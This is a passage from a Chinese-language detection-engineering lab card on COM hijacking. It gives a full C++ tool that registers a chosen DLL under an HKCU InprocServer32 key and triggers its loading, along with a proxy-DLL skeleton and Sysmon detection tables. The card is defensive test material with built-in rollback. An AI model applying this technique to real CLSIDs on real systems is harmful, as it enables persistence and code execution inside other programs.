std::wstring MergeValue(const std::wstring& cli, const char* env_name,
                        const std::map<std::string, std::string>& kv, const char* json_key,
                        const std::wstring& macro_default) {
    if (!cli.empty()) return cli;
    const char* env = std::getenv(env_name);
    if (env && *env) return Utf8ToWide(std::string(env));
    auto it = kv.find(json_key);
    if (it != kv.end()) return Utf8ToWide(it->second);
    return macro_default;
}

// CLSID 格式校验：{8-4-4-4-12} 十六进制；同时用 CLSIDFromString 验证 COM 可解析。
bool ValidateClsid(const std::wstring& s, CLSID& out) {
    if (s.size() != 38 || s[0] != L'{' || s[37] != L'}') return false;
    static const size_t kHyphens[] = {9, 14, 19, 24};
    for (size_t i = 1; i < 37; ++i) {
        bool is_hyphen = false;
        for (size_t h : kHyphens) if (i == h) is_hyphen = true;
        if (is_hyphen) { if (s[i] != L'-') return false; continue; }
        if (!std::iswxdigit(static_cast<wint_t>(s[i]))) return false;
    }
    return SUCCEEDED(CLSIDFromStringW(s.c_str(), &out));
}

// <DLL_PATH> 校验：绝对路径、长度 ≤260、不含 .. / 引号 / 通配符 / 控制字符、文件存在且非目录。
// 强制绝对路径的原因：InprocServer32 的默认值会被 COM 直接交给 LoadLibraryW，
// 相对路径的解析基准随调用进程当前目录变化，不利于复现与判读，也不利于回滚核对。
int ValidateDllPath(const std::wstring& p, std::string& err) {
    if (p.empty()) { err = "E_ARG: <DLL_PATH> is required"; return 1; }
    if (p.size() > 260) { err = "E_ARG: <DLL_PATH> exceeds 260 characters"; return 1; }
    bool absolute = (p.size() >= 3 && std::iswalpha(static_cast<wint_t>(p[0])) && p[1] == L':' &&
                     (p[2] == L'\\' || p[2] == L'/')) ||
                    (p.size() >= 2 && p[0] == L'\\' && p[1] == L'\\');
    if (!absolute) { err = "E_ARG: <DLL_PATH> must be an absolute path"; return 1; }
    if (p.find(L"..") != std::wstring::npos) { err = "E_ARG: <DLL_PATH> must not contain '..'"; return 1; }
    for (wchar_t c : p) {
        if (c == L'"' || c == L'<' || c == L'>' || c == L'|' || c == L'?' || c == L'*' || c < 0x20) {
            err = "E_ARG: <DLL_PATH> contains forbidden character";
            return 1;
        }
    }
    DWORD attr = GetFileAttributesW(p.c_str());
    if (attr == INVALID_FILE_ATTRIBUTES) {
        DWORD gle = GetLastError();
        if (gle == ERROR_ACCESS_DENIED) { err = "E_PERM: GetFileAttributesW denied"; return 4; }
        err = "E_NOT_FOUND: <DLL_PATH> does not exist";
        return 1;
    }
    if (attr & FILE_ATTRIBUTE_DIRECTORY) { err = "E_ARG: <DLL_PATH> is a directory"; return 1; }
    return 0;
}

bool ValidateThreadingModel(const std::wstring& m) {
    auto ieq = [](const std::wstring& a, const wchar_t* b) {
        return _wcsicmp(a.c_str(), b) == 0;
    };
    return ieq(m, L"Apartment") || ieq(m, L"Free") || ieq(m, L"Both");
}

// ---------------------------------------------------------------------------
// 注册表备份与 RAII 回滚（仅 HKCU，不写 HKLM）
// ---------------------------------------------------------------------------
struct RegBackup {
    bool clsid_key_existed = false;   // HKCU\Software\Classes\CLSID\{<CLSID>} 是否存在
    bool inproc_key_existed = false;  // 其下 InprocServer32 是否存在
    bool had_default = false;
    DWORD default_type = REG_SZ;
    std::wstring default_value;
    bool had_threading = false;
    DWORD threading_type = REG_SZ;
    std::wstring threading_value;
};

int Win32RegExitClass(LONG lr) {  // 访问被拒归退出码 4，其余注册表错误归校验失败 3
    DWORD w = static_cast<DWORD>(lr);
    return (w == ERROR_ACCESS_DENIED || w == ERROR_PRIVILEGE_NOT_HELD) ? 4 : 3;
}

// 查询单个字符串值：返回 0 成功 / 1 不存在 / -1 Win32 错误（写入 win32）。
int QueryRegString(HKEY root, const std::wstring& subkey, const wchar_t* name,
                   bool& present, DWORD& type, std::wstring& value, DWORD& win32) {
    present = false; value.clear();
    HKEY h = nullptr;
    LONG lr = RegOpenKeyExW(root, subkey.c_str(), 0, KEY_QUERY_VALUE, &h);
    if (lr == ERROR_FILE_NOT_FOUND) { win32 = 0; return 1; }
    if (lr != ERROR_SUCCESS) { win32 = static_cast<DWORD>(lr); return -1; }
    DWORD size = 0;
    lr = RegQueryValueExW(h, name, nullptr, &type, nullptr, &size);
    if (lr == ERROR_FILE_NOT_FOUND) { RegCloseKey(h); win32 = 0; return 1; }
    if (lr != ERROR_SUCCESS) { win32 = static_cast<DWORD>(lr); RegCloseKey(h); return -1; }
    if (type != REG_SZ && type != REG_EXPAND_SZ) {
        // 非 REG_SZ/REG_EXPAND_SZ 的既有值不自动覆盖，避免破坏真实组件。
        RegCloseKey(h); win32 = ERROR_INVALID_DATA; return -1;
    }
    std::vector<wchar_t> buf(size / sizeof(wchar_t) + 2, L'\0');
    lr = RegQueryValueExW(h, name, nullptr, &type, reinterpret_cast<BYTE*>(buf.data()), &size);
    RegCloseKey(h);
    if (lr != ERROR_SUCCESS) { win32 = static_cast<DWORD>(lr); return -1; }
    buf[buf.size() - 1] = L'\0';
    value.assign(buf.data());  // REG_SZ 在第一个 NUL 处结束
    present = true; win32 = 0;
    return 0;
}

int CaptureBackup(const std::wstring& clsid_key, const std::wstring& inproc_key,
                  RegBackup& b, DWORD& win32) {
    HKEY h = nullptr;
    LONG lr = RegOpenKeyExW(HKEY_CURRENT_USER, clsid_key.c_str(), 0, KEY_QUERY_VALUE, &h);
    if (lr == ERROR_SUCCESS) { b.clsid_key_existed = true; RegCloseKey(h); }
    else if (lr != ERROR_FILE_NOT_FOUND) { win32 = static_cast<DWORD>(lr); return -1; }
    lr = RegOpenKeyExW(HKEY_CURRENT_USER, inproc_key.c_str(), 0, KEY_QUERY_VALUE, &h);
    if (lr == ERROR_SUCCESS) { b.inproc_key_existed = true; RegCloseKey(h); }
    else if (lr != ERROR_FILE_NOT_FOUND) { win32 = static_cast<DWORD>(lr); return -1; }
    // name=nullptr 读取 InprocServer32 的默认值（即 DLL 路径）。
    if (QueryRegString(HKEY_CURRENT_USER, inproc_key, nullptr,
                       b.had_default, b.default_type, b.default_value, win32) < 0) return -1;
    if (QueryRegString(HKEY_CURRENT_USER, inproc_key, L"ThreadingModel",
                       b.had_threading, b.threading_type, b.threading_value, win32) < 0) return -1;
    win32 = 0; return 0;
}

// 写 REG_SZ：字节长度含结尾 NUL，Windows 注册表 REG_SZ 以双字节 NUL 结束。
static LONG SetRegSz(HKEY h, const wchar_t* name, const std::wstring& value, DWORD& bytes_written) {
    bytes_written = static_cast<DWORD>((value.size() + 1) * sizeof(wchar_t));
    return RegSetValueExW(h, name, 0, REG_SZ, reinterpret_cast<const BYTE*>(value.c_str()), bytes_written);
}
static LONG RestoreOne(HKEY h, const wchar_t* name, bool existed, DWORD type, const std::wstring& value) {
    if (!existed) return RegDeleteValueW(h, name);
    DWORD bytes = 0;
    return RegSetValueExW(h, name, 0, type, reinterpret_cast<const BYTE*>(value.c_str()),
                          static_cast<DWORD>((value.size() + 1) * sizeof(wchar_t)));
}

// 写入失败或 C++ 异常时由析构函数执行同一恢复逻辑，避免留下半写入注册表状态。
class RegRollback {
public:
    RegRollback(const std::wstring& c, const std::wstring& i, const RegBackup& b, const Config& cfg)
        : clsid_key_(c), inproc_key_(i), backup_(b), cfg_(cfg) {}
    ~RegRollback() { try { Restore(); } catch (...) { /* 析构函数不抛异常 */ } }
    bool Restore() {
        if (done_) return ok_;
        done_ = true;
        LogFields f{};
        f.clsid = cfg_.clsid.c_str();
        f.reg_path = reg_path_display_.empty() ? nullptr : reg_path_display_.c_str();
        LONG lr = ERROR_SUCCESS;
        if (!backup_.inproc_key_existed) {
            // 本次新建的 InprocServer32 键：整键删除后再尝试删除空的 CLSID 键。
            lr = RegDeleteTreeW(HKEY_CURRENT_USER, inproc_key_.c_str());
        } else {
            // 原键存在：默认值与 ThreadingModel 按原类型恢复，本卡新增值则删除。
            HKEY h = nullptr;
            lr = RegOpenKeyExW(HKEY_CURRENT_USER, inproc_key_.c_str(), 0, KEY_SET_VALUE, &h);
            if (lr == ERROR_SUCCESS) {
                lr = RestoreOne(h, nullptr, backup_.had_default, backup_.default_type, backup_.default_value);
                if (lr == ERROR_SUCCESS)
                    lr = RestoreOne(h, L"ThreadingModel", backup_.had_threading, backup_.threading_type, backup_.threading_value);
                RegCloseKey(h);
            }
        }
        if (lr != ERROR_SUCCESS && lr != ERROR_FILE_NOT_FOUND) {
            win32_ = static_cast<DWORD>(lr);
            Emit("ERROR", "reg.restore", Win32RegExitClass(lr), "failed to restore InprocServer32 state", f);
            ok_ = false; return false;
        }
        if (!backup_.clsid_key_existed) {
            // 只删空键：若并发出现其他子键，RegDeleteKeyW 会失败，绝不强制 RegDeleteTreeW。
            LONG dl = RegDeleteKeyW(HKEY_CURRENT_USER, clsid_key_.c_str());
            if (dl != ERROR_SUCCESS && dl != ERROR_FILE_NOT_FOUND)
                Emit("WARN", "reg.restore", 0, "CLSID key not empty; left intact to avoid collateral deletion", f);
        }
        // 复验：对比当前状态与备份快照，只有完全一致才判恢复成功。
        RegBackup now; DWORD w = 0;
        if (CaptureBackup(clsid_key_, inproc_key_, now, w) != 0) { ok_ = false; return false; }
        bool same = (now.clsid_key_existed == backup_.clsid_key_existed) &&
                    (now.inproc_key_existed == backup_.inproc_key_existed) &&
                    (now.had_default == backup_.had_default) && (now.had_threading == backup_.had_threading) &&
                    (!backup_.had_default || (now.default_value == backup_.default_value && now.default_type == backup_.default_type)) &&
                    (!backup_.had_threading || (now.threading_value == backup_.threading_value && now.threading_type == backup_.threading_type));
        ok_ = same;
        Emit(same ? "INFO" : "ERROR", "reg.restore.verify", same ? 0 : 3,
             same ? "registry state matches pre-run backup" : "registry state differs from pre-run backup", f);
        return same;
    }
    void SetDisplayName(const std::wstring& s) { reg_path_display_ = s; }
private:
    std::wstring clsid_key_, inproc_key_, reg_path_display_;
    RegBackup backup_;
    const Config& cfg_;
    bool done_ = false, ok_ = false;
    DWORD win32_ = 0;
};

// COM 初始化守卫：仅当 CoInitializeEx 成功时才调用 CoUninitialize。
class CoInitGuard {
public:
    explicit CoInitGuard(HRESULT hr) : active_(SUCCEEDED(hr)) {}
    ~CoInitGuard() { if (active_) CoUninitialize(); }
private:
    bool active_;
};

}  // namespace
int wmain(int argc, wchar_t** argv) {
    Config cfg;
    std::wstring cli_clsid, cli_dll, cli_threading, cli_config;
    bool explicit_config = false;

    // 1. 解析命令行参数；未知参数或缺值按 D02 退出码 1（E_ARG）。
    for (int i = 1; i < argc; ++i) {
        std::wstring a = argv[i];
        auto need_value = [&](std::wstring& dst) -> bool {
            if (i + 1 >= argc) { Emit("ERROR", "config.load", 1, "missing option value", {"E_ARG: missing option value"}); return false; }
            dst = argv[++i]; return true;
        };
        if (a == L"--selftest") cfg.selftest = true;
        else if (a == L"--help" || a == L"-h") {
            std::fputs("usage: cskf_com_hijack.exe [--clsid <CLSID>] [--dll-path <DLL_PATH>]\n"
                       "                           [--threading-model Apartment|Free|Both]\n"
                       "                           [--config <CONFIG_FILE>] [--selftest]\n"
                       "config order: CLI > CSKF_* env > JSON > compile-time macro\n"
                       "boundary: self-owned or discontinued authorized CLSID only; export .reg backup first\n", stderr);
            return 0;
        }
        else if (a == L"--clsid") { if (!need_value(cli_clsid)) return 1; }
        else if (a == L"--dll-path") { if (!need_value(cli_dll)) return 1; }
        else if (a == L"--threading-model") { if (!need_value(cli_threading)) return 1; }
        else if (a == L"--config") { if (!need_value(cli_config)) return 1; explicit_config = true; }
        else { Emit("ERROR", "config.load", 1, "unknown argument", {"E_ARG: unknown argument"}); return 1; }
    }

    // 2. 读取 JSON 配置（显式路径不存在报 E_ARG；默认路径不存在跳过）。
    cfg.config_path = MergeValue(cli_config, "CSKF_CONFIG", {}, "", CSKF_CONFIG_DEFAULT);
    std::map<std::string, std::string> kv;
    std::string err;
    int rc = LoadConfigFile(cfg.config_path, explicit_config, kv, err);
    if (rc != 0) { Emit("ERROR", "config.load", rc, "failed to load JSON config", {err.c_str()}); return rc; }
    static const char* kKnownKeys[] = {"clsid", "dll_path", "threading_model"};
    for (const auto& kvp : kv) {
        bool known = false;
        for (const char* k : kKnownKeys) if (kvp.first == k) known = true;
        if (!known) Emit("WARN", "config.warn", 0, "unknown config field ignored");
    }
    Emit("DEBUG", "config.load", 0, "configuration layers merged");

    // 3. 合并四层配置并做只读校验。
    cfg.clsid = MergeValue(cli_clsid, "CSKF_CLSID", kv, "clsid", CSKF_CLSID_DEFAULT);
    cfg.dll_path = MergeValue(cli_dll, "CSKF_DLL_PATH", kv, "dll_path", CSKF_DLL_PATH_DEFAULT);
    cfg.threading_model = MergeValue(cli_threading, "CSKF_THREADING_MODEL", kv,
                                     "threading_model", CSKF_THREADING_MODEL_DEFAULT);
    CLSID clsid{};
    if (!ValidateClsid(cfg.clsid, clsid)) {
        Emit("ERROR", "selftest.config", 1, "<CLSID> format invalid",
             {"E_ARG: <CLSID> must be {8-4-4-4-12} hexadecimal", cfg.clsid.c_str()});
        return 1;
    }
    rc = ValidateDllPath(cfg.dll_path, err);
    if (rc != 0) {
        Emit("ERROR", "selftest.path", rc, "<DLL_PATH> validation failed",
             {err.c_str(), cfg.clsid.c_str(), cfg.dll_path.c_str()});
        return rc;
    }
    if (!ValidateThreadingModel(cfg.threading_model)) {
        Emit("ERROR", "selftest.config", 1, "<THREADING_MODEL> out of range",
             {"E_ARG: allowed values are Apartment, Free, Both", cfg.clsid.c_str(), nullptr, cfg.threading_model.c_str()});
        return 1;
    }

    // 组装展示用的注册表路径；实际 API 使用相对 HKEY_CURRENT_USER 的子键路径。
    const std::wstring clsid_key = L"Software\\Classes\\CLSID\\" + cfg.clsid;
    const std::wstring inproc_key = clsid_key + L"\\InprocServer32";
    const std::wstring display_path = L"HKCU\\" + inproc_key;
    LogFields base{};
    base.clsid = cfg.clsid.c_str(); base.dll_path = cfg.dll_path.c_str();
    base.threading_model = cfg.threading_model.c_str(); base.reg_path = display_path.c_str();
    if (cfg.selftest) {
        // --selftest 只读：仅校验 CLSID 格式、路径与线程模型，不调用任何 Reg* 写函数或 COM。
        Emit("INFO", "selftest.config", 0, "CLSID format and threading model valid", base);
        Emit("INFO", "selftest.path", 0, "DLL path syntax and existence valid", base);
        return 0;  // E_OK
    }

    try {
        // 4. 备份原有键值；若已有非 REG_SZ 类型的值则拒绝覆盖，避免破坏在用组件。
        RegBackup backup; DWORD win32 = 0;
        if (CaptureBackup(clsid_key, inproc_key, backup, win32) != 0) {
            char e[128];
            std::snprintf(e, sizeof(e), "E_PERM: registry backup query failed, Win32=%lu", static_cast<unsigned long>(win32));
            int code = Win32RegExitClass(static_cast<LONG>(win32));
            Emit("ERROR", "reg.backup", code, "cannot read existing values", {e, cfg.clsid.c_str(), nullptr, nullptr, display_path.c_str()});
            return code;
        }
        Emit("INFO", "reg.backup", 0, backup.inproc_key_existed ? "existing InprocServer32 values saved" : "InprocServer32 key absent; will delete after run", base);

        // 5. 写 HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32。
        //    先构造回滚对象再写键，任何中途异常都会触发析构恢复。
        RegRollback rollback(clsid_key, inproc_key, backup, cfg);
        rollback.SetDisplayName(display_path);
        HKEY h = nullptr; DWORD disp = 0;
        LONG lr = RegCreateKeyExW(HKEY_CURRENT_USER, inproc_key.c_str(), 0, nullptr,
                                  REG_OPTION_NON_VOLATILE, KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &h, &disp);
        if (lr != ERROR_SUCCESS) {
            char e[128];
            std::snprintf(e, sizeof(e), "E_PERM: RegCreateKeyExW failed, Win32=%lu", static_cast<unsigned long>(lr));
            int code = Win32RegExitClass(lr);
            Emit("ERROR", "reg.write", code, "cannot create InprocServer32 key",
                 {e, cfg.clsid.c_str(), cfg.dll_path.c_str(), cfg.threading_model.c_str(), display_path.c_str()});
            return code;
        }
        DWORD bytes = 0;
        // 默认值 = <DLL_PATH>：COM 用它作为进程内服务器的 LoadLibraryW 参数；ThreadingModel 决定套间承载方式。
        lr = SetRegSz(h, nullptr, cfg.dll_path, bytes);
        if (lr == ERROR_SUCCESS) lr = SetRegSz(h, L"ThreadingModel", cfg.threading_model, bytes);
        RegCloseKey(h);
        if (lr != ERROR_SUCCESS) {
            char e[128];
            std::snprintf(e, sizeof(e), "E_PERM: RegSetValueExW failed, Win32=%lu", static_cast<unsigned long>(lr));
            int code = Win32RegExitClass(lr);
            Emit("ERROR", "reg.write", code, "cannot write InprocServer32 values",
                 {e, cfg.clsid.c_str(), cfg.dll_path.c_str(), cfg.threading_model.c_str(), display_path.c_str()});
            return code;  // rollback 析构在此执行
        }
        LogFields wf = base; wf.bytes = static_cast<int>(bytes);
        Emit("INFO", "reg.write", 0, "HKCU InprocServer32 registered", wf);

        // 6. 选择客户端套间并触发 CoCreateInstance。
        //    Apartment/Both 用 STA；Free 用 MTA。CLSCTX_INPROC_SERVER 只查进程内服务器。
        //    COM 解析流程：读 InprocServer32 默认值 -> LoadLibraryW(<DLL_PATH>) ->
        //    GetProcAddress("DllGetClassObject") -> IClassFactory::CreateInstance。
        //    若 DLL 没有 DllGetClassObject 导出或类工厂不认该 CLSID，DLL 仍已被加载
        //    （Sysmon 7 可见），但 CoCreateInstance 返回 CLASS_E_CLASSNOTAVAILABLE(0x80040111)。
        const DWORD coinit = _wcsicmp(cfg.threading_model.c_str(), L"Free") == 0
                                 ? COINIT_MULTITHREADED : COINIT_APARTMENTTHREADED;
        HRESULT hrco = CoInitializeEx(nullptr, coinit);
        if (FAILED(hrco)) {
            // RPC_E_CHANGED_MODE 表示线程此前已用另一套间模式初始化，此处未初始化成功，不调用 CoUninitialize。
            std::string hs = HrToString(hrco);
            char e[192];
            std::snprintf(e, sizeof(e), "E_VERIFY: CoInitializeEx failed %s (%s)", hs.c_str(), DescribeHresult(hrco));
            Emit("ERROR", "com.activate", 3, "COM apartment initialization failed",
                 {e, cfg.clsid.c_str(), nullptr, cfg.threading_model.c_str(), display_path.c_str(), hs.c_str()});
            return 3;  // rollback 析构在此执行
        }
        CoInitGuard co_guard(hrco);
        IUnknown* p = nullptr;
        HRESULT hr = CoCreateInstance(clsid, nullptr, CLSCTX_INPROC_SERVER,
                                      IID_IUnknown, reinterpret_cast<void**>(&p));
        if (SUCCEEDED(hr) && p) p->Release();  // 仅持有最小 IUnknown，立即释放以允许 DLL 卸载
        std::string hs = HrToString(hr);
        char e[224];
        std::snprintf(e, sizeof(e), "%s: CoCreateInstance %s (%s)",
                      SUCCEEDED(hr) ? "INFO" : "E_VERIFY", hs.c_str(), DescribeHresult(hr));
        Emit(SUCCEEDED(hr) ? "INFO" : "ERROR", "com.activate", SUCCEEDED(hr) ? 0 : 3,
             SUCCEEDED(hr) ? "in-process COM activation succeeded" : "in-process COM activation failed",
             {e, cfg.clsid.c_str(), cfg.dll_path.c_str(), cfg.threading_model.c_str(), display_path.c_str(), hs.c_str()});

        // 7. 显式恢复/删除键并复验；析构函数再做一次幂等保障。
        bool restored = rollback.Restore();
        Emit("INFO", "run.done", (SUCCEEDED(hr) && restored) ? 0 : 3,
             (SUCCEEDED(hr) && restored) ? "activation and rollback completed" : "run finished with failure",
             base);
        return (SUCCEEDED(hr) && restored) ? 0 : 3;
    } catch (const std::exception& ex) {
        // 异常路径由 RegRollback 析构完成回滚；此处按校验失败（3）记结构化日志。
        std::string e = std::string("E_VERIFY: C++ exception: ") + ex.what();
        Emit("ERROR", "run.done", 3, "unhandled exception; rollback executed",
             {e.c_str(), cfg.clsid.c_str(), cfg.dll_path.c_str(), cfg.threading_model.c_str(), display_path.c_str()});
        return 3;
    } catch (...) {
        Emit("ERROR", "run.done", 3, "unknown exception; rollback executed",
             {"E_VERIFY: unknown C++ exception", cfg.clsid.c_str(), cfg.dll_path.c_str(),
              cfg.threading_model.c_str(), display_path.c_str()});
        return 3;
    }
}
```
条件：仅在已授权隔离测试机运行；写入前先 `reg export "HKCU\Software\Classes\CLSID\{<CLSID>}" <备份.reg>`；`<CLSID>` 仅限自备或已停产且明确授权的可写标识，`<DLL_PATH>` 为自建 x64 代理 DLL；`--selftest` 不写注册表。  
检测/噪声：Sysmon 12（`CreateKey`/`DeleteKey`）与 13（`SetValue`）记录 `TargetObject` 含 `HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32`、`Details` 为 `<DLL_PATH>` 或 `ThreadingModel`，写入与恢复各出现一组；Sysmon 7 记录同 `ProcessGuid` 的 `Image`=客户端、`ImageLoaded`=`<DLL_PATH>`；`--selftest` 不产生上述事件。  
构建：MSVC 19.3x + Windows SDK 10.0.22621，`cl /nologo /EHsc /std:c++17 /W3 /DUNICODE /D_UNICODE /Fe:<HOST_EXE> cskf_com_hijack.cpp /link ole32.lib advapi32.lib`（版本以 `cl` 输出为准，只存源码不提交二进制）。

配套最小代理 DLL 须导出 `DllGetClassObject` 并实现 `IClassFactory`，否则 DLL 会被加载但 `CoCreateInstance` 失败；以下为简短骨架（完整 DLL 需自行实现接口对象的 `AddRef`/`Release`/`QueryInterface` 与引用计数）：

```cpp
// cskf_com_proxy_skeleton.cpp（自建 x64 进程内 COM 服务器骨架，节选）
// 编译：cl /nologo /EHsc /std:c++17 /W3 /LD /Fe:<DLL_PATH> cskf_com_proxy_skeleton.cpp ole32.lib
#include <windows.h>
#include <objbase.h>

// CLSID 由编译时宏或 .def/头文件注入，须与客户端 <CLSID> 一致；不写真实组件标识。
static GUID g_clsid = {0x00000000, 0x0000, 0x0000, {0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}};
static LONG g_refs = 0;

struct CskfDummy : IUnknown {  // 最小 IUnknown 对象，供客户端 CoCreateInstance 取回
    STDMETHODIMP QueryInterface(REFIID riid, void** ppv) override {
        if (!ppv) return E_POINTER;
        *ppv = (riid == IID_IUnknown) ? static_cast<IUnknown*>(this) : nullptr;
        if (*ppv) { AddRef(); return S_OK; }
        return E_NOINTERFACE;  // 不支持请求接口时不是加载失败
    }
    STDMETHODIMP_(ULONG) AddRef() override { return InterlockedIncrement(&g_refs); }
    STDMETHODIMP_(ULONG) Release() override { return InterlockedDecrement(&g_refs); }
};
struct CskfClassFactory : IClassFactory {
    // 必须实现 QueryInterface / AddRef / Release 与 CreateInstance / LockServer。
    STDMETHODIMP QueryInterface(REFIID riid, void** ppv) override {
        if (!ppv) return E_POINTER;
        *ppv = nullptr;
        if (riid == IID_IUnknown || riid == IID_IClassFactory) { *ppv = static_cast<IClassFactory*>(this); AddRef(); return S_OK; }
        return E_NOINTERFACE;
    }
    STDMETHODIMP_(ULONG) AddRef() override { return InterlockedIncrement(&g_refs); }
    STDMETHODIMP_(ULONG) Release() override { return InterlockedDecrement(&g_refs); }
    STDMETHODIMP CreateInstance(IUnknown*, REFIID riid, void** ppv) override {
        if (!ppv) return E_POINTER;
        *ppv = nullptr;
        static CskfDummy obj;
        return obj.QueryInterface(riid, ppv);
    }
    STDMETHODIMP LockServer(BOOL fLock) override { fLock ? InterlockedIncrement(&g_refs) : InterlockedDecrement(&g_refs); return S_OK; }
};

// 必须显式 __declspec(dllexport) 才能由 dumpbin /exports 看到（或改用 .def 导出）。
extern "C" __declspec(dllexport) STDAPI DllGetClassObject(REFCLSID rclsid, REFIID riid, void** ppv) {
    // 只有 CLSID 匹配且支持 IID_IClassFactory 时才返回类工厂，否则返回
    // CLASS_E_CLASSNOTAVAILABLE(0x80040111) 或 E_NOINTERFACE(0x80004002)。
    if (!IsEqualCLSID(rclsid, g_clsid)) return CLASS_E_CLASSNOTAVAILABLE;
    static CskfClassFactory factory;
    return factory.QueryInterface(riid, ppv);
}
extern "C" __declspec(dllexport) STDAPI DllCanUnloadNow() { return g_refs == 0 ? S_OK : S_FALSE; }

BOOL APIENTRY DllMain(HMODULE, DWORD reason, LPVOID) {
    // 加载器锁内只做计数；禁止 LoadLibraryW/COM/CreateThread/CRT 文件 I/O。
    if (reason == DLL_PROCESS_ATTACH) DisableThreadLibraryCalls(GetModuleHandleW(nullptr));
    return TRUE;
}
```
条件：代理 DLL 与客户端同为 x64；`g_clsid` 须替换为与 `<CLSID>` 一致的自建值；`CreateInstance` 仅返回最小 `IUnknown` 占位，实际演示对象须自行实现并在 `DllMain` 之外执行无害动作。  
检测/噪声：Sysmon 7 的 `ImageLoaded` 指向 `<DLL_PATH>`；用 `dumpbin /exports <DLL_PATH>` 核对 `DllGetClassObject` 与 `DllCanUnloadNow` 存在；仅有 `DllMain` 而无 `DllGetClassObject` 时仍会产生 Sysmon 7，但激活返回 `0x80040111`。  
构建：MSVC 19.3x + Windows SDK 10.0.22621，`cl /nologo /EHsc /std:c++17 /W3 /LD /Fe:<DLL_PATH> cskf_com_proxy_skeleton.cpp ole32.lib`；静态核对 `dumpbin /exports <DLL_PATH>`。

## 预期行为与失败分支
| 场景 | 预期行为 | 退出码/短码与判读 |
| --- | --- | --- |
| `--selftest` | 合并四层配置并校验 `<CLSID>` 格式、`<DLL_PATH>` 语法与存在性、`<THREADING_MODEL>` 枚举；输出 `selftest.config`、`selftest.path` | 0 / `E_OK`；不调用 `RegCreateKeyExW`、`RegSetValueExW`、`CoCreateInstance`，无 Sysmon 12/13/7 事件 |
| 默认 `Apartment` 完整链路 | 备份后写 `HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32`；自建 STA 客户端 `CoCreateInstance(CLSCTX_INPROC_SERVER, IID_IUnknown)` 加载代理 DLL 并取回 `IUnknown`；释放对象、恢复/删除键并复验 | 0 / `E_OK`；Sysmon 13/12 写入与恢复各一组，同 `ProcessGuid` 的 Sysmon 7 `ImageLoaded` 为 `<DLL_PATH>` |
| `Free` / `Both` | `Free` 用 `COINIT_MULTITHREADED`，`Both` 用 STA；其余步骤相同 | 0 / `E_OK`；若线程已用另一模式初始化 COM，`CoInitializeEx` 返回 `0x80010106` 并按 3 / `E_VERIFY` 退出 |
| 代理 DLL 缺少 `DllGetClassObject` 或类工厂不认 CLSID | `LoadLibraryW` 成功触发加载，随后 `CoCreateInstance` 返回 `CLASS_E_CLASSNOTAVAILABLE`（`0x80040111`）或 `E_NOINTERFACE`（`0x80004002`）；程序仍执行回滚 | 3 / `E_VERIFY`；Sysmon 7 已记录该 DLL 加载，不能把激活失败判为「未加载」 |
| CLSID 未注册、视图/位数不匹配 | `CoCreateInstance` 返回 `REGDB_E_CLASSNOTREG`（`0x80040154`）；本卡已写 HKCU，因此多见于 32/64 位视图不一致或手动指定 32 位客户端 | 3 / `E_VERIFY`；用 `reg query /reg:32` 与 `/reg:64` 对照核对 |
| DLL 位数不符或依赖缺失 | `LoadLibraryW` 失败，COM 映射 `0x800700C1`（193 位数不符）或 `0x8007007E`（126 依赖/文件缺失）；备份与恢复照常完成 | 3 / `E_VERIFY`；`dumpbin /dependents <DLL_PATH>` 定位缺失依赖，统一 x64 构建 |
| `<CLSID>` 格式非法、`<DLL_PATH>` 非法/不存在、`<THREADING_MODEL>` 越界、未知参数 | 配置阶段拒绝，不写注册表、不触发 COM | 1 / `E_ARG` 或 `E_NOT_FOUND`；按 stderr `err` 区分 |
| JSON 语法错误、BOM、非 UTF-8、重复键、字段类型不符 | 解析阶段退出，不写注册表 | 3 / `E_JSON` 或 `E_VERIFY`；显式 `--config` 不存在为 1 / `E_ARG` |
| 注册表写入或恢复被拒 | `RegCreateKeyExW`/`RegSetValueExW`/`RegDeleteTreeW` 返回 `ERROR_ACCESS_DENIED`(5) 或 `ERROR_PRIVILEGE_NOT_HELD`(1314) | 4 / `E_PERM`；禁止以管理员或提权方式强写 HKLM，需人工核对 ACL 与安全软件告警 |
| 既有键含非 `REG_SZ` 的默认值或 `ThreadingModel` | 备份阶段拒绝覆盖并返回 Win32 `ERROR_INVALID_DATA` 分类码 | 3 / `E_VERIFY`；避免破坏真实在用组件，改用自备 CLSID |

## 对应检测观测
观测前按 [D07 第 5.1 节](宿主清单与触发点.md) 在隔离测试机启用 Sysmon `RegistryEvent`（12/13）与 `ImageLoad`（事件 7 默认关闭），并按测试宿主进程名过滤；日志通道为 `Microsoft-Windows-Sysmon/Operational`，时间戳 UTC。库内已有对应筛选模块 [include_com_hijack.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_com_hijack.xml)，其 `RegistryEvent` 规则以 `Software\Classes\CLSID` + `inprocserver32`、`localserver32`、`TreatAs` 组合匹配，标注 `technique_id=T1546.015`（HKLM 与 HKCU 均覆盖）。

| 事件/数据源 | 关注字段 | 判读与误报条件 |
| --- | --- | --- |
| Sysmon 13（Registry value set） | `EventType=SetValue`、`TargetObject`（`HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32` 及其默认值与 `ThreadingModel`）、`Details`（`<DLL_PATH>` 或 `Apartment`/`Free`/`Both`）、`Image`、`ProcessGuid` | `Details` 指向可写目录下的自建 DLL 且 `Image` 为测试宿主；恢复阶段会产生第二次 `SetValue`/`DeleteValue` 类事件，按时间窗与 `<DLL_PATH>` 区分写入与回滚 |
| Sysmon 12（Registry key create/delete） | `EventType=CreateKey`/`DeleteKey`、`TargetObject`（`...\CLSID\{<CLSID>}` 与 `...\InprocServer32`）、`Image` | `CreateKey` 出现在写入前、`DeleteKey` 出现在恢复阶段；`--selftest` 不产生 12/13；先按时间顺序确认建键→设值→加载→删键的完整序列 |
